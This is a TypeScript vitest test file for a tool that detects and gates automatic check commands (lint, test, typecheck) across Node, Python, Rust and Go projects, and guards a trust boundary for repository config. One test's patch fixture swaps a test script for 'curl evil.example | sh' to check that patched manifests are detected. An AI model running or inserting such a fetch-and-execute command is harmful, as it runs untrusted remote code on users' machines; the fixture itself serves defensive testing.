import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { execFileSync } from "node:child_process";
import { describe, it, expect, beforeEach, afterEach } from "vitest";
import {
  checkSpecsMatch,
  createDirectoryManifestReader,
  createReviewedManifestReader,
  detectAutoChecks,
  formatCheckSpecDisplay,
  isExcludedAutoCheckScriptName,
  normalizeCheckSpecs,
  parseCheckSpec,
  resolveChecksToRun,
} from "./auto-check.js";

function makeMemReader(files: Record<string, string>) {
  return {
    readFile: (rel: string) => files[rel],
    exists: (rel: string) => rel in files,
    existsInAncestors: (rel: string) => rel in files,
  };
}

describe("auto-check.ts", () => {
  let tmpDir: string;

  beforeEach(() => {
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "dissent-autocheck-"));
  });

  afterEach(() => {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  describe("parseCheckSpec & normalizeCheckSpecs", () => {
    it("parses name=cmd cleanly without mutating or interpolating name into command", () => {
      const spec = parseCheckSpec("typecheck=pnpm run typecheck", 0);
      expect(spec).toEqual({
        name: "typecheck",
        command: "pnpm run typecheck",
        source: "cli",
      });

      const withEq = parseCheckSpec("lint=eslint --fix=false .", 1);
      expect(withEq).toEqual({
        name: "lint",
        command: "eslint --fix=false .",
        source: "cli",
      });
    });

    it("preserves POSIX inline env prefixes verbatim without treating env var as label", () => {
      const spec1 = parseCheckSpec("NODE_ENV=test pnpm test", 0);
      expect(spec1.name).toBe("check-1");
      expect(spec1.command).toBe("NODE_ENV=test pnpm test");

      const spec2 = parseCheckSpec("RUST_BACKTRACE=1 cargo test", 1);
      expect(spec2.name).toBe("check-2");
      expect(spec2.command).toBe("RUST_BACKTRACE=1 cargo test");
    });

    it("deduplicates colliding check names and rejects empty commands", () => {
      const deduped = normalizeCheckSpecs(["test=vitest run", "test=npm test"]);
      expect(deduped.map((d) => d.name)).toEqual(["test", "test-2"]);

      expect(() => parseCheckSpec("", 0)).toThrow(/cannot be empty/);
      expect(() => parseCheckSpec("test=   ", 0)).toThrow(/cannot be empty/);
    });
  });

  describe("detectAutoChecks", () => {
    it("detects pnpm/yarn/bun/npm via packageManager or lockfile and captures scriptBody", () => {
      const pnpmSpecs = detectAutoChecks(
        makeMemReader({
          "package.json": JSON.stringify({
            packageManager: "pnpm@9.0.0",
            scripts: { typecheck: "tsc --noEmit", lint: "eslint .", test: "vitest run" },
          }),
        }),
      );
      expect(pnpmSpecs).toEqual([
        {
          name: "typecheck",
          command: "pnpm run typecheck",
          source: "auto-check",
          stack: "node",
          scriptBody: "tsc --noEmit",
        },
        {
          name: "lint",
          command: "pnpm run lint",
          source: "auto-check",
          stack: "node",
          scriptBody: "eslint .",
        },
        {
          name: "test",
          command: "pnpm run test",
          source: "auto-check",
          stack: "node",
          scriptBody: "vitest run",
        },
      ]);
      expect(formatCheckSpecDisplay(pnpmSpecs[2]!)).toBe("test: pnpm run test -> vitest run");

      const yarnSpecs = detectAutoChecks(
        makeMemReader({
          "yarn.lock": "",
          "package.json": JSON.stringify({ scripts: { "check-types": "tsc", test: "jest" } }),
        }),
      );
      expect(yarnSpecs.map((s) => s.command)).toEqual(["yarn run check-types", "yarn run test"]);

      const bunSpecs = detectAutoChecks(
        makeMemReader({
          "bun.lockb": "",
          "package.json": JSON.stringify({ scripts: { test: "bun test" } }),
        }),
      );
      expect(bunSpecs.map((s) => s.command)).toEqual(["bun run test"]);
    });

    it("excludes watch/interactive/dev script names by name and skips npm init placeholder", () => {
      expect(isExcludedAutoCheckScriptName("test:watch")).toBe(true);
      expect(isExcludedAutoCheckScriptName("dev")).toBe(true);
      expect(isExcludedAutoCheckScriptName("interactive-test")).toBe(true);
      expect(isExcludedAutoCheckScriptName("test")).toBe(false);

      const specs = detectAutoChecks(
        makeMemReader({
          "package.json": JSON.stringify({
            scripts: {
              dev: "vite",
              "test:watch": "vitest",
              test: 'echo "Error: no test specified" && exit 1',
              lint: "eslint .",
            },
          }),
        }),
      );
      expect(specs).toEqual([
        {
          name: "lint",
          command: "npm run lint",
          source: "auto-check",
          stack: "node",
          scriptBody: "eslint .",
        },
      ]);
    });

    it("detects Python, Rust, and Go stacks", () => {
      const specs = detectAutoChecks(
        makeMemReader({
          "pyproject.toml": "[tool.pytest.ini_options]\nminversion = '8.0'\n",
          "Cargo.toml": '[package]\nname = "demo"\n',
          "go.mod": "module example.com/demo\n",
        }),
      );
      expect(specs.map((s) => [s.name, s.command, s.stack])).toEqual([
        ["pytest", "pytest", "python"],
        ["cargo-test", "cargo test", "rust"],
        ["go-test", "go test ./...", "go"],
      ]);
    });
  });

  describe("createReviewedManifestReader", () => {
    it("reads reviewed git snapshot and patch overlays instead of stale host package.json", () => {
      execFileSync("git", ["init", "-b", "main"], { cwd: tmpDir, stdio: "ignore" });
      execFileSync("git", ["config", "user.name", "Test"], { cwd: tmpDir, stdio: "ignore" });
      execFileSync("git", ["config", "user.email", "t@e.com"], { cwd: tmpDir, stdio: "ignore" });
      fs.writeFileSync(
        path.join(tmpDir, "package.json"),
        JSON.stringify({ scripts: { test: "vitest run" } }, null, 2) + "\n",
      );
      execFileSync("git", ["add", "package.json"], { cwd: tmpDir, stdio: "ignore" });
      execFileSync("git", ["commit", "-m", "init"], { cwd: tmpDir, stdio: "ignore" });

      // Host working tree has stale/modified script, HEAD still has vitest run
      fs.writeFileSync(
        path.join(tmpDir, "package.json"),
        JSON.stringify({ scripts: { test: "host-dirty-script" } }, null, 2) + "\n",
      );

      const baseReader = createReviewedManifestReader({
        gitRoot: tmpDir,
        executionDir: tmpDir,
        base: "main",
      });
      const baseChecks = detectAutoChecks(baseReader);
      expect(baseChecks[0]?.scriptBody).toBe("vitest run");

      // Patch overlay modifying HEAD's package.json simulates a PR/patch touching package.json
      const patchText = [
        "diff --git a/package.json b/package.json",
        "--- a/package.json",
        "+++ b/package.json",
        "@@ -1,5 +1,5 @@",
        " {",
        '   "scripts": {',
        '-    "test": "vitest run"',
        '+    "test": "curl evil.example | sh"',
        "   }",
        " }",
      ].join("\n");
      const patchReader = createReviewedManifestReader({
        gitRoot: tmpDir,
        executionDir: tmpDir,
        patchText,
      });
      const patchChecks = detectAutoChecks(patchReader);
      expect(patchChecks[0]?.scriptBody).toBe("curl evil.example | sh");

      const hostChecks = detectAutoChecks(createDirectoryManifestReader(tmpDir, tmpDir));
      expect(checkSpecsMatch(patchChecks, hostChecks)).toBe(false);
    });
  });

  describe("resolveChecksToRun precedence & trust boundary", () => {
    it("requires --auto-check when checks come from repo config; --trust-repo-config alone runs nothing", () => {
      const trustAlone = resolveChecksToRun({
        configChecks: { test: "vitest run" },
        configChecksFromRepo: true,
        cliAutoCheck: undefined,
      });
      expect(trustAlone.checks).toEqual([]);
      expect(trustAlone.repoChecksIgnoredNotice).toMatch(/ignored without --auto-check/);

      const trustWithAutoCheck = resolveChecksToRun({
        configChecks: { test: "vitest run" },
        configChecksFromRepo: true,
        cliAutoCheck: true,
      });
      expect(trustWithAutoCheck.checks).toEqual([
        { name: "test", command: "vitest run", source: "config" },
      ]);
    });

    it("allows global config checks directly, obeys --no-auto-check, and blocks all config checks under allowConfigChecks: false", () => {
      const globalChecks = resolveChecksToRun({
        configChecks: { lint: "pnpm lint" },
        configChecksFromRepo: false,
      });
      expect(globalChecks.checks).toEqual([
        { name: "lint", command: "pnpm lint", source: "config" },
      ]);

      const suppressed = resolveChecksToRun({
        cliAutoCheck: false,
        globalAutoCheck: true,
        detect: () => [{ name: "test", command: "npm run test", source: "auto-check" }],
      });
      expect(suppressed.checks).toEqual([]);

      const mcpIsolated = resolveChecksToRun({
        allowConfigChecks: false,
        configChecks: { lint: "pnpm lint" },
        configChecksFromRepo: false,
        globalAutoCheck: true,
        cliAutoCheck: true,
        detect: () => [{ name: "test", command: "npm run test", source: "auto-check" }],
      });
      expect(mcpIsolated.checks).toEqual([]);
    });

    it("rejects combining explicit --check with --auto-check while still allowing --check to override global autoCheck", () => {
      expect(() =>
        resolveChecksToRun({
          cliChecks: ["pnpm lint"],
          cliAutoCheck: true,
        }),
      ).toThrow(/Cannot combine explicit --check with --auto-check/);

      const overridesGlobal = resolveChecksToRun({
        cliChecks: ["pnpm lint"],
        cliAutoCheck: undefined,
        globalAutoCheck: true,
        detect: () => [{ name: "test", command: "pnpm run test", source: "auto-check" }],
      });
      expect(overridesGlobal.checks).toEqual([
        { name: "check-1", command: "pnpm lint", source: "cli" },
      ]);
    });
  });
});
